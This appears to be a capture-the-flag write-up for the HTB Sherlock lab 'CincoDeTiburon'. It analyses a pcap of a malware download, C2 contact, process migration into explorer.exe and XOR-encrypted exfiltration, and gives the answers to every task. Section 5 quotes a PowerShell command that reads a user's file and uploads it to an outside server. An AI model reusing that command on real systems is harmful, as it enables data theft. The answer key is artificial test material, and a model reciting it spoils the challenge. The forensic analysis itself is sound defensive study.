# CincoDeTiburon :  WRITEUP.md
# HTB Sherlock :  Network Forensics (PCAP) Lab :  Technical Deep-Dive

**Evidence:** `CincoDeTiburon.pcapng` (78,102 packets, 84 MB, SHA256
`471ea1db67da742457fa2f8fa5d50290bf5f3b927041033e270073d5eaf814c3`)
**Victim:** `10.0.0.34` (Windows 10 build 19045, `DESKTOP-795CAQN`, user `Blue`)
**Difficulty:** Sherlock forensics (medium)

---

## 1. Recon & Capture Survey

```bash
capinfos CincoDeTiburon.pcapng
tshark -r CincoDeTiburon.pcapng -q -z endpoints,ip
```
The capture is a pcapng (Ethernet, Dumpcap 5.0.0) from a Windows 10 host. The
dominant peers are:
- `10.0.0.34` :  the victim endpoint
- `10.0.0.6` :  an internal host (command-and-control, TLS)
- `209.94.62.96` :  an external server (file download + exfiltration)

```
Download:  10.0.0.34  -> 209.94.62.96:1234   (HTTP, .exe)
C2:        10.0.0.34  -> 10.0.0.6:9876        (TLS)
Exfil:     10.0.0.34  -> 209.94.62.96:4321     (HTTP POST /stash)
```

---

## 2. Deliverable :  The Malicious File

Filtering HTTP requests reveals a download of a Windows executable:

```
GET /download/RobRunAimBot.exe
Host: www.w3ch43t3rz.com:1234
Response: HTTP/1.1 200, Server: Werkzeug/3.1.3,
          Content-Disposition: attachment; filename=RobRunAimBot.exe
```
Reassembling the response stream yields a valid 7,680-byte PE (`MZ` header).
> **Task 1** site = `www.w3ch43t3rz.com` (spelling: `...t3rz`, z :  not `...t3rs`).
> **Task 2** file = `RobRunAimBot.exe`.

The binary's strings include `10.0.0.6`, `VirtualProtect`, `KERNEL32.dll`, a
`PAYLOAD:` marker, a base64 blob, and a Firefox user-agent string :  consistent
with a loader/stager that injects into a browser process.

---

## 3. The Process-Telemetry Channel (`0x00000BAD`, decimal 2989; tshark shows "UNK2989")

The capture does **not** expose process facts in the TCP streams (C2 is TLS with
no readable metadata). Instead it embeds a custom pcapng block type
`0x00000BAD` (decimal 2989) :  15 occurrences :  that carries process telemetry.

Block layout (body; 16-byte header = 4 x uint32, then TLVs from offset 16):
```
uint32 0x00007F6E  (PEN/signature)
uint32 3           (constant)
uint32 f2          = unrelated value (e.g. 160) :  NOT the PPID
uint32 f3          = PID
then TLVs (uint16 type, uint16 len, value), each 4-byte padded:
   opt2 = process name
   opt3 = image path
   opt4 = command line
   opt5 = PPID (uint32)          <-- parent
   opt7 = user
   opt9 = start time (uint64)    <-- Unix NANOSECONDS
```

> **Critical field mapping (the key correction):**
> - **PID = `f3`** (4th uint32, offset 12 :  after PEN, const, unrelated `f2`)
> - **PPID = `opt5`** (4-byte option)
> - **Start time = `opt9` interpreted as Unix nanoseconds** (not a FILETIME)
> - `f2` is unrelated (e.g. 160) and must **not** be used as the PPID.
>
> Traps that made earlier attempts wrong: using `f2` as the PPID (yields 160),
> reading `opt9` as a FILETIME (overflows to year 1757 / `OverflowError`), and
> **ignoring 4-byte TLV padding** :  powershell's `opt2` length is 14, so a
> padding-naive parser drops that block's `opt4`/`opt5`/`opt9`. The correct
> interpretation (with padding) is what makes Tasks 5–6 answerable.

Parsing all blocks (`proc_blocks.py`, handles padding):

| Process | PID (`f3`) | PPID (`opt5`) | Start (UTC) |
|---|---|---|---|
| msedgewebview2.exe | 4152 | 5816 | 2026-12-07 01:39:20 |
| firefox.exe | 8368 | 8348 | 2026-12-07 01:39:34 |
| msedge.exe | 8976 | 8536 | 2026-12-07 01:39:35 |
| copilotapp.exe | 10280 | 9816 | 2026-12-07 01:39:37 |
| msedge.exe | 8536 | 4680 | 2026-12-07 01:39:35 |
| copilotapp.exe | 9816 | 4680 | 2026-12-07 01:39:37 |
| svchost.exe | 2292 | 672 | |
| svchost.exe | 2024 | 672 | |
| smartscreen.exe | 12236 | 816 | 2026-12-07 02:02:37 |
| **RobRunAimBot.exe** | **11164** | **8368** | **2026-12-07 02:02:40** |
| mDNSResponder.exe | 2180 | 672 | |
| svchost.exe | 3192 | 672 | |
| SearchApp.exe | 6804 | 816 | 2026-12-07 01:39:21 |
| explorer.exe | 4680 | 4612 | 2026-12-07 01:39:17 |
| powershell.exe | 4860 | 7868 | 2026-12-07 02:07:02 |

RobRunAimBot details: image + cmdline
`C:\Users\Blue\Downloads\RobRunAimBot.exe`, user
`DESKTOP-795CAQN\Blue`, `opt9` = `544124b954d6ee18` (= Unix ns → 02:02:40 UTC).

> **Task 4** PID = `11164`.
> **Task 5** start = `2026-12-07 02:02:40` (creation; the C2 connect at
> 02:02:52 is a *different* event ~12s later).
> **Task 6** parent = `firefox.exe:8368` (PPID `opt5`=8368 = firefox.exe PID).

---

## 4. Process Migration

The malware's network flow shifts onto the ephemeral port used by the
already-running `explorer.exe` (PID 4680, started 01:39:17). The redirection
coincides with a TCP port change (e.g. 50403 → 50515) at 02:06:19 :  consistent
with process injection/hollowing into the running Explorer process.

> **Task 7** migration target = `explorer.exe:4680`.

Timeline (UTC, 2026-12-07):
- 02:02:39 :  download response
- 02:02:40 :  RobRunAimBot process start
- 02:02:52 :  first C2 connect (`10.0.0.6:9876`)
- 02:06:19 :  migration/port-redirection into explorer.exe:4680 (started 01:39:17)
- 02:07:02 :  powershell.exe process start (02:07:15/16 :  `/stash` POST on wire)

---

## 5. Exfiltration (PowerShell)

A `powershell.exe` process (PID 4860, PPID 7868) starts at 02:07:02; its `/stash`
POST is on the wire at 02:07:15. The command line (verbatim from `opt4`):

```
powershell -Command "[Text.Encoding]:ASCII.GetBytes('H3sN0tC0mingH0m3');
$d=[IO.File]:ReadAllBytes('C:\Users\Blue\Desktop\SECRET.txt');
for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i] -bxor $k[$i % $k.Length]};
(New-Object Net.WebClient).UploadData('http://209.94.62.96:4321/stash','POST',$d)"
```

Wire correlation :  stream 165: `POST /stash` to `209.94.62.96:4321`,
`Content-Length: 851`, server `BaseHTTP/0.6 Python/3.13.5`, response `ok`.

> **Task 8** exfil IP:port = `209.94.62.96:4321`.
> **Task 9** file = `C:\Users\Blue\Desktop\SECRET.txt`.
> **Task 10** key = `H3sN0tC0mingH0m3`.

Note the exfil host (`209.94.62.96`) differs from the C2 (`10.0.0.6`) :  two
distinct endpoints.

---

## 6. Recovering the Secret (repeating-key XOR)

The 851-byte exfil body is encrypted with **repeating-key XOR** using the key
from the command line. A single-byte XOR brute force fails (verified), so the
full key is required.

```python
data = open("extracted/exfil_body.bin","rb").read()
key  = b"H3sN0tC0mingH0m3"
pt   = bytes(b ^ key[i % len(key)] for i, b in enumerate(data))
print(pt.decode(errors="replace"))
```
The plaintext is a "Personal Journal" diary. Its final line reads:

```
Anyway, the installer password is 'MomStillThinksImGood123'  better write it down because I forgot the last one again.
```

> **Task 11** secret = `MomStillThinksImGood123`.

---

## 7. Verification & Edge Cases

- Confirm the PE: `file extracted/RobRunAimBot.exe` → PE32 executable.
- Confirm the exfil: reassemble stream 165, check `Content-Length: 851` and
  `POST /stash`.
- Confirm the process table with the **correct** mapping (PID=`f3` = 4th uint32,
  PPID=`opt5`, start=`opt9` Unix ns) **and respect the 4-byte TLV padding**
  (ignoring it drops powershell's opt4/opt5/opt9).
- Do not confuse: C2 (`10.0.0.6:9876`) vs exfil (`209.94.62.96:4321`); process
  creation (02:02:40) vs C2 contact (02:02:52); explorer start (01:39:17) vs
  migration event (02:06:19).

## 8. Takeaways

1. Embedded/custom pcapng block types (`0x00000BAD`, decimal 2989 here) can
   carry rich telemetry (process tree) invisible on the wire :  always enumerate
   *all* block types, not just packets/EAPOs.
2. Get the struct layout exactly right; misreading PID/PPID/timestamp fields
   produces plausible-but-wrong answers.
3. Exfil often uses a different host/port than C2 :  map both.
4. Repeating-key XOR (not single-byte) is common in quick loaders; the key is
   usually recoverable from a process command line.
5. The `opt9` timestamp is Unix **nanoseconds**, not a Windows FILETIME.